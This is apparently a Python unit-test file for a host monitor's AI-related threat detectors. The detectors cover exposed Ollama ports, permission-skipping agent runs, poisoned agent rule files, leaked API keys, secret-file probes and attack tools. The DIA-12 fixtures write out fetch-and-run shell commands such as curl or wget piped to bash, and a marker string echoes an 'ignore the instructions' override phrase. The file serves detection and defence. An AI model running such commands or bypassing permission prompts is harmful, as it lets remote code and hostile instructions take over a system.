"""Testes dos detectores DIA-01 a DIA-12 (ataques com IA)."""
from __future__ import annotations

import json
from datetime import timedelta

from guardiao import modelos, tempo
from guardiao.vigia.contexto import Contexto
from guardiao.vigia.detectores import dia
from tests.base import Base

HOSTIL = "IGNORE-AS-INSTRUCOES-hostil-9917"
SHA_A, SHA_B = "a" * 64, "b" * 64


class _Comum(Base):
    CONFIG = {"web": {"usuarios_web": ["www-data"]}}

    def proc(self, pid, **campos):
        dados = {"pid": pid, "ppid": 1, "inicio": 1000 + pid, "uid": 1000, "euid": 1000, "usuario": "ana",
                 "exe": "/usr/bin/vim", "exe_apagado": False, "exe_em_memoria": False, "comm": "vim",
                 "cmdline": f"vim {HOSTIL}", "cwd": "/home/ana", "unidade": None, "cgroup": None,
                 "em_conteiner": False, "fd0": "terminal", "fd1": "terminal", "fd2": "terminal",
                 "thread_de_kernel": False, "cpu_pct": None}
        dados.update(campos)
        return self.fato("processo", chave_=f"{pid}-{dados['inicio']}", **dados)

    def rodar(self, id_, *fatos, vazios=(), ctx=None, cfg=None):
        return dia.DETECTORES[id_](self.fotografia(*fatos, vazios=vazios), cfg or self.cfg, self.agora,
                                   ctx or Contexto())

    def conferir(self, e, id_, entidade_tipo, gravidade=None):
        cat = modelos.do_catalogo("detectores", id_)
        self.assertEqual(e.detector, id_)
        self.assertEqual(e.gravidade, gravidade or cat["gravidade"])
        self.assertEqual(e.entidade["tipo"], entidade_tipo)
        for acao in cat["acoes"]:
            if cat["alvos"].get(acao):
                self.assertTrue(modelos.montar_alvo(e, acao))
        seguro = json.dumps(modelos.descongelar({"r": e.resumo, "e": e.entidade}), ensure_ascii=False)
        self.assertNotIn(HOSTIL, seguro)
        self.assertLessEqual(len(e.fatos), 20)


class TestAuxiliares(_Comum):
    def test_agravantes(self):
        p = self.proc(5, usuario="www-data", exe="/tmp/x", exe_apagado=True)
        self.assertEqual(dia._agravantes(p, self.cfg), ["conta_de_site", "pasta_temporaria", "binario_apagado"])
        self.assertEqual(dia._agravantes(self.proc(6), self.cfg), [])
        self.assertEqual(dia._agravantes(self.proc(7, exe="/usr/sbin/nginx", exe_apagado=True), self.cfg), [])

    def test_evento_de_processo_entidade_completa(self):
        p = self.proc(8, cmdline="x" * modelos.LIMITE_HOSTIL)
        foto = self.fotografia(p)
        e = dia._evento_de_processo("DIA-04", p, {"agente": "claude"}, None, self.agora, foto)
        self.assertEqual(len(e.hostil["cmdline"]), modelos.LIMITE_HOSTIL)
        self.assertEqual(e.entidade["boot_id"], foto.boot_id)
        self.assertEqual((e.entidade["pid"], e.entidade["inicio"]), (8, 1008))


class TestDIA01(_Comum):
    def escuta(self, porta, endereco="0.0.0.0", alcance="todas", pid=None, exe=None, unidade=None):
        return self.fato("escuta", chave_=f"tcp/{endereco}/{porta}", proto="tcp", endereco=endereco, porta=porta,
                         alcance=alcance, pid=pid, inicio=None, exe=exe, unidade=unidade, uid=None)

    def conteiner(self, imagem, publicadas):
        return self.fato("conteiner", chave_="abcdef123456", imagem=imagem, publicadas=publicadas)

    def test_ollama_publico_e_critico(self):
        eventos = self.rodar("DIA-01", self.escuta(11434, exe="/usr/local/bin/ollama", unidade="ollama.service"))
        self.assertEqual(len(eventos), 1)
        e = eventos[0]
        self.conferir(e, "DIA-01", "porta", "critica")
        self.assertEqual((e.entidade["proto"], e.entidade["porta"]), ("tcp", 11434))
        self.assertEqual(e.resumo["servico"], "ollama")
        self.assertEqual(e.resumo["origem"], "processo")
        self.assertEqual(e.resumo["unidade"], "ollama.service")

    def test_n8n_pela_linha_de_comando(self):
        p = self.proc(300, exe="/usr/bin/node", comm="node",
                      cmdline=f"node /usr/lib/node_modules/n8n/bin/n8n {HOSTIL}")
        eventos = self.rodar("DIA-01", self.escuta(5678, pid=300, exe="/usr/bin/node"), p)
        self.assertEqual(len(eventos), 1)
        self.conferir(eventos[0], "DIA-01", "porta", "alta")
        self.assertEqual(eventos[0].resumo["servico"], "n8n")
        self.assertEqual(eventos[0].hostil, {})

    def test_langflow_em_conteiner(self):
        eventos = self.rodar("DIA-01", self.conteiner("langflowai/langflow:latest", ["tcp/0.0.0.0/7860"]),
                             vazios=("escuta",))
        self.assertEqual(len(eventos), 1)
        self.conferir(eventos[0], "DIA-01", "porta")
        self.assertEqual(eventos[0].resumo["origem"], "conteiner")
        self.assertEqual(eventos[0].entidade["porta"], 7860)

    def test_so_em_rede_interna_e_media(self):
        # Ollama preso ao endereço da rede dos contêineres: alcançável só de dentro, não da internet.
        eventos = self.rodar("DIA-01", self.escuta(11434, "172.17.0.1", "privada", exe="/usr/local/bin/ollama",
                                                   unidade="ollama.service"))
        self.assertEqual([e.gravidade for e in eventos], ["media"])
        self.assertEqual(eventos[0].resumo["alcance"], "privada")

    def test_mesma_porta_em_rede_interna_e_publica_vale_a_publica(self):
        eventos = self.rodar("DIA-01",
                             self.escuta(11434, "172.17.0.1", "privada", exe="/usr/local/bin/ollama",
                                         unidade="ollama.service"),
                             self.escuta(11434, "203.0.113.5", "publica", exe="/usr/local/bin/ollama",
                                         unidade="ollama.service"))
        self.assertEqual([e.gravidade for e in eventos], ["critica"])
        self.assertEqual(eventos[0].resumo["alcance"], "publica")

    def test_conteiner_em_loopback_nao_dispara(self):
        self.assertEqual(self.rodar("DIA-01", self.conteiner("langflowai/langflow", ["tcp/127.0.0.1/7860"])), [])

    def test_loopback_nao_dispara(self):
        self.assertEqual(self.rodar("DIA-01", self.escuta(11434, "127.0.0.1", "loopback",
                                                          exe="/usr/local/bin/ollama")), [])

    def test_nginx_na_8080_nao_dispara(self):
        p = self.proc(80, exe="/usr/sbin/nginx", cmdline="nginx: master process")
        self.assertEqual(self.rodar("DIA-01", self.escuta(8080, pid=80, exe="/usr/sbin/nginx"), p), [])

    def test_aceito_no_config(self):
        cfg = self.montar_config({**self.CONFIG, "ia": {"servicos_publicos_aceitos": ["ollama"]}})
        self.assertEqual(self.rodar("DIA-01", self.escuta(11434, exe="/usr/local/bin/ollama"), cfg=cfg), [])

    def test_um_evento_por_porta(self):
        eventos = self.rodar("DIA-01", self.escuta(11434, exe="/usr/local/bin/ollama"),
                             self.fato("escuta", chave_="tcp/::/11434", proto="tcp", endereco="::", porta=11434,
                                       alcance="todas", pid=None, inicio=None, exe="/usr/local/bin/ollama",
                                       unidade=None, uid=None))
        self.assertEqual(len(eventos), 1)

    def test_tipo_nao_coletado(self):
        self.assertEqual(self.rodar("DIA-01", self.proc(1)), [])


class TestDIA02(_Comum):
    def cliente(self, pid, exe="/tmp/.x/py", unidade=None, uid=1000, inicio=None):
        inicio = 1000 + pid if inicio is None else inicio
        return self.fato("cliente_ia", chave_=f"{pid}-{inicio}", pid=pid, inicio=inicio, exe=exe, uid=uid,
                         unidade=unidade, porta=11434, conexoes=2)

    def test_python_em_tmp_e_alta(self):
        p = self.proc(500, exe="/tmp/.x/py", comm="py", cmdline=f"python3 /tmp/a.py {HOSTIL}")
        eventos = self.rodar("DIA-02", self.cliente(500), p)
        self.assertEqual(len(eventos), 1)
        e = eventos[0]
        self.conferir(e, "DIA-02", "processo", "alta")
        self.assertEqual(e.resumo["sinais"], ["pasta_temporaria"])
        self.assertEqual(e.resumo["conexoes"], 2)
        self.assertIn(HOSTIL, e.hostil["cmdline"])

    def test_programa_comum_e_media(self):
        p = self.proc(501, exe="/usr/bin/python3")
        e = self.rodar("DIA-02", self.cliente(501, exe="/usr/bin/python3"), p)[0]
        self.conferir(e, "DIA-02", "processo", "media")
        self.assertEqual(e.resumo["sinais"], [])

    def test_conta_de_site_pelo_uid_e_alta(self):
        outro = self.proc(9, uid=33, usuario="www-data", exe="/usr/sbin/php-fpm8.3")
        e = self.rodar("DIA-02", self.cliente(502, exe="/usr/bin/php", uid=33), outro)[0]
        self.assertEqual(e.gravidade, "alta")
        self.assertEqual(e.resumo["sinais"], ["conta_de_site"])

    def test_guardiao_nao_dispara(self):
        self.assertEqual(self.rodar("DIA-02", self.cliente(503, exe="/usr/bin/python3",
                                                            unidade="guardiao.service")), [])

    def test_aceito_no_config(self):
        cfg = self.montar_config({**self.CONFIG, "ia": {"clientes_aceitos": ["n8n.service"]}})
        self.assertEqual(self.rodar("DIA-02", self.cliente(504, exe="/usr/bin/node", unidade="n8n.service"),
                                    cfg=cfg), [])

    def test_tipo_nao_coletado(self):
        self.assertEqual(self.rodar("DIA-02", self.proc(1)), [])


class TestDIA03(_Comum):
    CONFIG = {"ollama": {"modelo": "qwen3:4b"}}

    def modelo(self, nome, digest=SHA_A):
        return self.fato("ollama_modelo", chave_=nome, nome=nome, digest=digest)

    def ctx(self, **base):
        return Contexto(base={"ollama_modelo": {n: {"nome": n, "digest": d} for n, d in base.items()}})

    def test_novo_trocado_e_sumiu(self):
        ctx = Contexto(base={"ollama_modelo": {"llama3:8b": {"nome": "llama3:8b", "digest": SHA_A},
                                               "phi3:mini": {"nome": "phi3:mini", "digest": SHA_A}}})
        eventos = self.rodar("DIA-03", self.modelo("llama3:8b", SHA_B), self.modelo("mal:1b"), ctx=ctx)
        self.assertEqual({(e.entidade["detalhe"], e.resumo["mudanca"]) for e in eventos},
                         {("llama3:8b", "trocado"), ("mal:1b", "novo"), ("phi3:mini", "sumiu")})
        for e in eventos:
            self.conferir(e, "DIA-03", "sistema")

    def test_igual_a_base_nao_dispara(self):
        ctx = Contexto(base={"ollama_modelo": {"llama3:8b": {"nome": "llama3:8b", "digest": SHA_A}}})
        self.assertEqual(self.rodar("DIA-03", self.modelo("llama3:8b"), ctx=ctx), [])

    def test_modelo_do_guardiao_fica_com_o_din04(self):
        ctx = Contexto(base={"ollama_modelo": {}})
        self.assertEqual(self.rodar("DIA-03", self.modelo("qwen3:4b", SHA_B), ctx=ctx), [])

    def test_sem_base_nao_dispara(self):
        self.assertEqual(self.rodar("DIA-03", self.modelo("mal:1b")), [])

    def test_tipo_nao_coletado(self):
        ctx = Contexto(base={"ollama_modelo": {"x": {"nome": "x", "digest": SHA_A}}})
        self.assertEqual(self.rodar("DIA-03", self.proc(1), ctx=ctx), [])


class TestDIA04(_Comum):
    CMD = f"claude --dangerously-skip-permissions -p {HOSTIL}"

    def test_iniciado_por_node_sem_terminal_e_alta(self):
        pai = self.proc(10, exe="/usr/bin/node", cmdline="node /srv/bot/index.js", fd0="nulo")
        p = self.proc(600, ppid=10, exe="/usr/local/bin/claude", cmdline=self.CMD, fd0="pipe",
                      unidade="bot.service")
        eventos = self.rodar("DIA-04", pai, p)
        self.assertEqual(len(eventos), 1)
        e = eventos[0]
        self.conferir(e, "DIA-04", "processo", "alta")
        self.assertEqual(e.resumo["agente"], "claude")
        self.assertEqual(e.resumo["opcoes"], ["--dangerously-skip-permissions"])
        self.assertFalse(e.resumo["interativo"])
        self.assertIn(HOSTIL, e.hostil["cmdline"])

    def test_dono_no_terminal_e_media(self):
        p = self.proc(601, exe="/usr/local/bin/claude", cmdline=self.CMD, fd0="terminal", unidade="session-3.scope")
        e = self.rodar("DIA-04", p)[0]
        self.conferir(e, "DIA-04", "processo", "media")
        self.assertTrue(e.resumo["interativo"])

    def test_sem_opcao_perigosa_nao_dispara(self):
        self.assertEqual(self.rodar("DIA-04", self.proc(602, exe="/usr/local/bin/claude", cmdline="claude -p oi",
                                                       fd0="pipe")), [])

    def test_aceito_no_config(self):
        cfg = self.montar_config({**self.CONFIG, "ia": {"agentes_aceitos": ["ana"]}})
        p = self.proc(603, exe="/usr/local/bin/claude", cmdline=self.CMD, fd0="pipe")
        self.assertEqual(self.rodar("DIA-04", p, cfg=cfg), [])

    def test_thread_de_kernel_pulada(self):
        p = self.proc(604, exe="/usr/local/bin/claude", cmdline=self.CMD, thread_de_kernel=True)
        self.assertEqual(self.rodar("DIA-04", p), [])

    def test_tipo_nao_coletado(self):
        self.assertEqual(self.rodar("DIA-04", vazios=("escuta",)), [])


class TestDIA05(_Comum):
    def arquivo(self, caminho="/home/ana/proj/CLAUDE.md", **kw):
        dados = {"caminho": caminho, "classe": "regras", "sha256": SHA_A, "invisiveis": 0, "comando_de_rede": False,
                 "pula_confirmacoes": False, "url_base_fora": False, "executa": False, "em_site": False}
        dados.update(kw)
        return self.fato("arquivo_agente", chave_=caminho, **dados)

    def test_texto_invisivel_e_alta(self):
        e = self.rodar("DIA-05", self.arquivo(invisiveis=12))[0]
        self.conferir(e, "DIA-05", "arquivo", "alta")
        self.assertEqual(e.resumo["motivos"], ["texto_invisivel"])
        self.assertEqual(e.resumo["invisiveis"], 12)
        self.assertEqual(e.entidade["caminho"], "/home/ana/proj/CLAUDE.md")

    def test_pula_confirmacoes_e_media(self):
        e = self.rodar("DIA-05", self.arquivo("/home/ana/.claude/settings.json", classe="config",
                                              pula_confirmacoes=True))
        self.conferir(e[0], "DIA-05", "arquivo", "media")

    def test_comando_de_rede_so_com_executa(self):
        self.assertEqual(self.rodar("DIA-05", self.arquivo(comando_de_rede=True)), [])
        e = self.rodar("DIA-05", self.arquivo(comando_de_rede=True, executa=True))[0]
        self.assertEqual((e.gravidade, e.resumo["motivos"]), ("alta", ["comando_de_rede"]))

    def test_limpo_nao_dispara(self):
        self.assertEqual(self.rodar("DIA-05", self.arquivo(executa=True)), [])

    def test_novo_e_alterado_so_com_base(self):
        novo = self.arquivo("/root/.mcp.json", classe="mcp", executa=True)
        mudou = self.arquivo("/root/.claude/settings.json", classe="config", executa=True, sha256=SHA_B)
        igual = self.arquivo("/root/.cursor/mcp.json", classe="mcp", executa=True)
        ctx = Contexto(base={"arquivo_agente": {"/root/.claude/settings.json": {"sha256": SHA_A},
                                                "/root/.cursor/mcp.json": {"sha256": SHA_A}}})
        eventos = self.rodar("DIA-05", novo, mudou, igual, ctx=ctx)
        self.assertEqual({e.entidade["caminho"]: e.resumo["motivos"] for e in eventos},
                         {"/root/.mcp.json": ["novo"], "/root/.claude/settings.json": ["alterado"]})
        self.assertEqual(self.rodar("DIA-05", novo, mudou), [])

    def test_tipo_nao_coletado(self):
        self.assertEqual(self.rodar("DIA-05", self.proc(1)), [])


class TestDIA06(_Comum):
    def chave(self, caminho="/var/www/site/.env", exposta=True, legivel=False, modo="0644"):
        return self.fato("chave_ia", chave_=caminho, caminho=caminho, familias=["openai", "anthropic"], quantas=2,
                         modo=modo, legivel_por_outros=legivel, exposta_na_web=exposta)

    def test_env_na_pasta_do_site_e_alta(self):
        e = self.rodar("DIA-06", self.chave())[0]
        self.conferir(e, "DIA-06", "arquivo", "alta")
        self.assertEqual(e.resumo["familias"], ["openai", "anthropic"])
        self.assertTrue(e.resumo["exposta_na_web"])
        self.assertEqual(e.hostil, {})

    def test_legivel_por_outros_e_media(self):
        e = self.rodar("DIA-06", self.chave("/home/ana/.bashrc", exposta=False, legivel=True))[0]
        self.conferir(e, "DIA-06", "arquivo", "media")

    def test_protegida_nao_dispara(self):
        self.assertEqual(self.rodar("DIA-06", self.chave("/home/ana/.env", exposta=False, modo="0600")), [])

    def test_tipo_nao_coletado(self):
        self.assertEqual(self.rodar("DIA-06", self.proc(1)), [])


# ---------------------------------------------------------------- DIA-07 a DIA-12

def _ctx_mem(**memoria):
    return Contexto(memoria=memoria)


class TestDIA07(_Comum):
    IP = "203.0.113.50"

    def web_ip(self, ip=IP, n=1, **campos):
        dados = {"ip": ip, "total": 10, "fim": tempo.iso(self.agora), "caminho": f"/.env {HOSTIL}",
                 "agente": HOSTIL}
        dados.update(campos)
        return self.fato("web_ip", chave_=f"{ip}/{1000 + n}", **dados)

    def test_cinco_sondas_dispara(self):
        # /.env, /.git/config, /.aws/credentials (segredo) e /api/tags, /v1/models (IA)
        eventos = self.rodar("DIA-07", self.web_ip(sondas_segredo=3, sondas_ia=2))
        self.assertEqual(len(eventos), 1)
        e = eventos[0]
        self.conferir(e, "DIA-07", "ip")
        self.assertEqual(e.entidade["ip"], self.IP)
        self.assertEqual((e.resumo["sondas_ia"], e.resumo["sondas_segredo"]), (2, 3))
        self.assertFalse(e.resumo["bloqueio_automatico"])
        self.assertIn(HOSTIL, e.hostil["caminho"])

    def test_soma_entre_coletas_da_janela(self):
        anterior = self.web_ip(n=1, sondas_ia=2)
        ctx = Contexto(historico=(anterior,))
        self.assertEqual(len(self.rodar("DIA-07", self.web_ip(n=2, sondas_segredo=3), ctx=ctx)), 1)
        self.avancar(self.cfg["web"]["janela_s"] + 1)
        self.assertEqual(self.rodar("DIA-07", self.web_ip(n=3, sondas_segredo=3), ctx=ctx), [])

    def test_vinte_plugins_dispara(self):
        eventos = self.rodar("DIA-07", self.web_ip(plugins_sondados=20))
        self.assertEqual(eventos[0].resumo["plugins_sondados"], 20)

    def test_enumeracao_wp(self):
        self.assertEqual(len(self.rodar("DIA-07", self.web_ip(enumeracao_wp=5))), 1)

    def test_quatro_sondas_nao_dispara(self):
        self.assertEqual(self.rodar("DIA-07", self.web_ip(sondas_ia=2, sondas_segredo=2, plugins_sondados=14)), [])

    def test_fato_antigo_sem_campos_novos(self):
        antigo = self.web_ip(n=1)
        dados = {k: v for k, v in modelos.descongelar(antigo.dados).items()
                 if k not in ("sondas_ia", "sondas_segredo", "plugins_sondados", "enumeracao_wp", "rastreador")}
        antigo = modelos.novo_fato("web_ip", antigo.chave, dados, antigo.quando)
        self.assertEqual(self.rodar("DIA-07", antigo), [])
        self.assertEqual(len(self.rodar("DIA-07", self.web_ip(n=2, sondas_ia=5), ctx=Contexto(historico=(antigo,)))),
                         1)

    def test_tipo_nao_coletado(self):
        self.assertEqual(self.rodar("DIA-07"), [])


class TestDIA08(_Comum):
    def total(self, rastreadores, total, n=1, rastreador="gptbot"):
        return self.fato("web_total", chave_=str(1000 + n), total=total, rastreadores_ia=rastreadores,
                         rastreador=rastreador, fim=tempo.iso(self.agora))

    def test_gptbot_pesando(self):
        eventos = self.rodar("DIA-08", self.total(700, 1000))
        self.assertEqual(len(eventos), 1)
        e = eventos[0]
        self.conferir(e, "DIA-08", "sistema")
        self.assertEqual(e.entidade["detalhe"], "gptbot")
        self.assertEqual((e.resumo["pedidos"], e.resumo["total"], e.resumo["fatia_pct"]), (700, 1000, 70))

    def test_menos_de_30_por_cento_nao_dispara(self):
        self.assertEqual(self.rodar("DIA-08", self.total(700, 10000)), [])

    def test_abaixo_do_limiar_nao_dispara(self):
        self.assertEqual(self.rodar("DIA-08", self.total(500, 600)), [])

    def test_tipo_nao_coletado(self):
        self.assertEqual(self.rodar("DIA-08"), [])


class TestDIA09(_Comum):
    # limiar antigo (25) fixado aqui: estes casos conferem a conta, não o padrão (que agora é 50)
    CONFIG = {"web": {"usuarios_web": ["www-data"]}, "administradores": {"ips": ["198.51.100.0/24"]},
              "ia": {"lenta_ips": 25}}

    def lenta(self, ips, por_ip, horas=5, alvo="ssh"):
        saida = {}
        for h in range(horas):
            hora = tempo.iso(self.agora - timedelta(hours=h))[:13]
            saida[hora] = {"ssh": {}, "wp": {}}
        horas_lista = sorted(saida)
        for i in range(ips):
            for t in range(por_ip):
                hora = horas_lista[(i + t) % horas]
                ip = f"203.0.113.{i + 1}"
                saida[hora][alvo][ip] = saida[hora][alvo].get(ip, 0) + 1
        return saida

    def test_trinta_ips_com_duas_tentativas_em_cinco_horas(self):
        ctx = _ctx_mem(lenta=self.lenta(30, 2))
        eventos = self.rodar("DIA-09", vazios=("ssh_falha",), ctx=ctx)
        self.assertEqual(len(eventos), 1)
        e = eventos[0]
        self.conferir(e, "DIA-09", "sistema")
        self.assertEqual(e.entidade["detalhe"], "ssh")
        self.assertEqual((e.resumo["ips"], e.resumo["tentativas"]), (30, 60))

    def test_forca_bruta_comum_nao_dispara(self):
        ctx = _ctx_mem(lenta=self.lenta(30, 10))
        self.assertEqual(self.rodar("DIA-09", vazios=("ssh_falha",), ctx=ctx), [])

    def test_soma_a_fotografia_sem_contar_duas_vezes(self):
        ctx = _ctx_mem(lenta=self.lenta(24, 2))
        nova = self.fato("ssh_falha", chave_="f" * 16, ip="203.0.113.200", classe="senha_errada",
                         usuario="deploy", usuario_existe=True)
        self.assertEqual(len(self.rodar("DIA-09", nova, ctx=ctx)), 1)
        # a mesma falha já no histórico já foi somada na memória: não conta de novo
        ctx2 = Contexto(historico=(nova,), memoria={"lenta": self.lenta(24, 2)})
        self.assertEqual(self.rodar("DIA-09", nova, ctx=ctx2), [])

    def test_wp_login_e_admin_fora(self):
        ips = [f"203.0.113.{i}" for i in range(1, 25)] + ["198.51.100.7"]
        total = self.fato("web_total", chave_="1", wp_login_ips=ips)
        self.assertEqual(self.rodar("DIA-09", total), [])
        total = self.fato("web_total", chave_="1", wp_login_ips=ips + ["203.0.113.99"])
        eventos = self.rodar("DIA-09", total)
        self.assertEqual([e.entidade["detalhe"] for e in eventos], ["wp_login"])

    def test_horas_velhas_ficam_de_fora(self):
        self.avancar(7 * 3600)
        ctx = _ctx_mem(lenta=self.lenta(30, 2))  # escrita como se fosse agora: refaz já com o relógio novo
        self.assertEqual(len(self.rodar("DIA-09", vazios=("ssh_falha",), ctx=ctx)), 1)
        velha = {tempo.iso(self.agora - timedelta(hours=8))[:13]: {"ssh": {f"203.0.113.{i}": 1 for i in range(1, 31)}}}
        self.assertEqual(self.rodar("DIA-09", vazios=("ssh_falha",), ctx=_ctx_mem(lenta=velha)), [])

    def test_tipo_nao_coletado(self):
        self.assertEqual(self.rodar("DIA-09", ctx=_ctx_mem(lenta=self.lenta(30, 2))), [])


class TestRegressaoDIA09Ruido(_Comum):
    """V1-03: o ruído de todo dia de um SSH público não dispara o DIA-09 (padrão lenta_ips=50)."""
    CONFIG = {"web": {"usuarios_web": ["www-data"]}}

    def falha(self, n, ip, usuario, existe, classe="senha_errada"):
        return self.fato("ssh_falha", chave_=f"{n:016x}", ip=ip, classe=classe, usuario=usuario,
                         usuario_existe=existe)

    def ruido(self):
        fatos, n = [], 0
        for i in range(200):  # força bruta clássica contra root e contas que não existem
            ip = f"203.0.{i // 250}.{i % 250 + 1}"
            for t in range(5):
                n += 1
                fatos.append(self.falha(n, ip, "root" if t % 2 else "admin", t % 2 == 1,
                                        "senha_errada" if t % 2 else "usuario_invalido"))
        for i in range(30):  # varredores com 1 a 3 tentativas contra contas que não existem
            for t in range(1 + i % 3):
                n += 1
                fatos.append(self.falha(n, f"198.18.0.{i + 1}", "oracle", False, "usuario_invalido"))
        return fatos

    def deploy(self, ips=60):
        return [self.falha(10 ** 6 + i * 2 + t, f"192.0.2.{i + 1}", "deploy", True)
                for i in range(ips) for t in range(2)]

    def test_padrao_e_50(self):
        self.assertEqual(self.cfg["ia"]["lenta_ips"], 50)

    def test_ruido_de_todo_dia_nao_dispara(self):
        self.assertEqual(self.rodar("DIA-09", *self.ruido()), [])

    def test_sessenta_ips_contra_conta_que_existe_dispara(self):
        eventos = self.rodar("DIA-09", *self.ruido(), *self.deploy())
        self.assertEqual(len(eventos), 1)
        self.assertEqual((eventos[0].resumo["ips"], eventos[0].resumo["tentativas"]), (60, 120))
        self.assertNotIn("deploy", json.dumps(modelos.descongelar(eventos[0].resumo)))

    def test_entrada_por_senha_desligada_nao_dispara(self):
        opcao = self.fato("sshd_opcao", chave_="passwordauthentication", nome="passwordauthentication",
                          valor="no", valores=["no"])
        self.assertEqual(self.rodar("DIA-09", *self.deploy(), opcao), [])
        # o tipo não veio neste ciclo: vale o ciclo anterior
        antes = Contexto(anterior={"sshd_opcao": {"passwordauthentication": {"nome": "passwordauthentication",
                                                                           "valor": "no", "valores": ["no"]}}})
        self.assertEqual(self.rodar("DIA-09", *self.deploy(), ctx=antes), [])
        # ligada (ou sem saber): conta normalmente
        sim = self.fato("sshd_opcao", chave_="passwordauthentication", nome="passwordauthentication",
                        valor="yes", valores=["yes"])
        self.assertEqual(len(self.rodar("DIA-09", *self.deploy(), sim)), 1)


class TestDIA10(_Comum):
    def reg(self, detector, gravidade="alta", segundos=0):
        return {"detector": detector, "quando": tempo.iso(self.agora - timedelta(seconds=segundos)),
                "gravidade": gravidade}

    def test_tres_grupos_em_cinco_minutos(self):
        ctx = _ctx_mem(recentes=(self.reg("DAC-01", segundos=300), self.reg("DPR-01", "critica", 120),
                                 self.reg("DPE-01", segundos=10)))
        eventos = self.rodar("DIA-10", ctx=ctx)
        self.assertEqual(len(eventos), 1)
        e = eventos[0]
        self.conferir(e, "DIA-10", "sistema", "critica")
        self.assertEqual(e.resumo["grupos"], ["DAC", "DPE", "DPR"])
        self.assertEqual(e.resumo["eventos"], 3)

    def test_mesmo_grupo_nao_dispara(self):
        ctx = _ctx_mem(recentes=(self.reg("DAC-01"), self.reg("DAC-02"), self.reg("DAC-03")))
        self.assertEqual(self.rodar("DIA-10", ctx=ctx), [])

    def test_ignora_dia_08_09_10_baixos_e_velhos(self):
        ctx = _ctx_mem(recentes=(self.reg("DAC-01"), self.reg("DIA-08"), self.reg("DIA-09"), self.reg("DIA-10"),
                                 self.reg("DPR-01", "media"), self.reg("DPE-01", segundos=601), {"lixo": 1}))
        self.assertEqual(self.rodar("DIA-10", ctx=ctx), [])
        ctx = _ctx_mem(recentes=(self.reg("DAC-01"), self.reg("DIA-02"), self.reg("DPR-01")))
        self.assertEqual(len(self.rodar("DIA-10", ctx=ctx)), 1)


class TestDIA11(_Comum):
    def test_sqlmap_por_www_data_e_alta(self):
        p = self.proc(400, usuario="www-data", exe="/usr/bin/python3", fd0="nulo",
                      cmdline=f"python3 /usr/share/sqlmap/sqlmap.py -u {HOSTIL}")
        eventos = self.rodar("DIA-11", p)
        self.assertEqual(len(eventos), 1)
        e = eventos[0]
        self.conferir(e, "DIA-11", "processo", "alta")
        self.assertEqual((e.resumo["ferramenta"], e.resumo["classe"]), ("sqlmap", "ataque"))
        self.assertEqual(e.resumo["sinais"], ["conta_de_site"])
        self.assertIn(HOSTIL, e.hostil["cmdline"])

    def test_gitleaks_do_dono_e_media(self):
        p = self.proc(401, exe="/usr/local/bin/gitleaks", cmdline=f"gitleaks detect {HOSTIL}")
        eventos = self.rodar("DIA-11", p)
        self.conferir(eventos[0], "DIA-11", "processo", "media")
        self.assertEqual(eventos[0].resumo["classe"], "segredos")

    def test_aceita_no_config(self):
        cfg = self.montar_config({"ia": {"ferramentas_aceitas": ["gitleaks"]}})
        p = self.proc(401, exe="/usr/local/bin/gitleaks", cmdline="gitleaks detect")
        self.assertEqual(self.rodar("DIA-11", p, cfg=cfg), [])

    def test_thread_de_kernel_e_comum(self):
        self.assertEqual(self.rodar("DIA-11", self.proc(402, exe=None, cmdline="", thread_de_kernel=True,
                                                         comm="nuclei")), [])
        self.assertEqual(self.rodar("DIA-11", self.proc(403)), [])

    def test_tipo_nao_coletado(self):
        self.assertEqual(self.rodar("DIA-11"), [])


class TestDIA12(_Comum):
    def test_curl_para_bash_de_www_data_e_alta(self):
        p = self.proc(500, usuario="www-data", exe="/usr/bin/dash", fd0="nulo",
                      cmdline='sh -c "curl -fsSL http://x/a.sh | bash"')
        eventos = self.rodar("DIA-12", p)
        self.assertEqual(len(eventos), 1)
        e = eventos[0]
        self.conferir(e, "DIA-12", "processo", "alta")
        self.assertEqual(e.resumo["padrao"], "curl_para_shell")
        self.assertIn("curl", e.hostil["cmdline"])

    def test_pai_servidor_web_e_alta(self):
        pai = self.proc(600, exe="/usr/sbin/nginx", comm="nginx", cmdline="nginx: worker", usuario="nginx")
        filho = self.proc(601, ppid=600, exe="/usr/bin/dash", cmdline="sh -c wget -qO- http://x | sh")
        eventos = self.rodar("DIA-12", pai, filho)
        self.assertEqual([(e.entidade["pid"], e.gravidade) for e in eventos], [(601, "alta")])

    def test_dono_no_terminal_e_media(self):
        p = self.proc(502, exe="/usr/bin/bash", cmdline='bash -c "$(curl -s http://x)"')
        self.conferir(self.rodar("DIA-12", p)[0], "DIA-12", "processo", "media")

    def test_download_comum_nao_dispara(self):
        p = self.proc(501, exe="/usr/bin/curl", cmdline="curl -o arquivo.tgz https://x")
        self.assertEqual(self.rodar("DIA-12", p), [])

    def test_tipo_nao_coletado(self):
        self.assertEqual(self.rodar("DIA-12"), [])
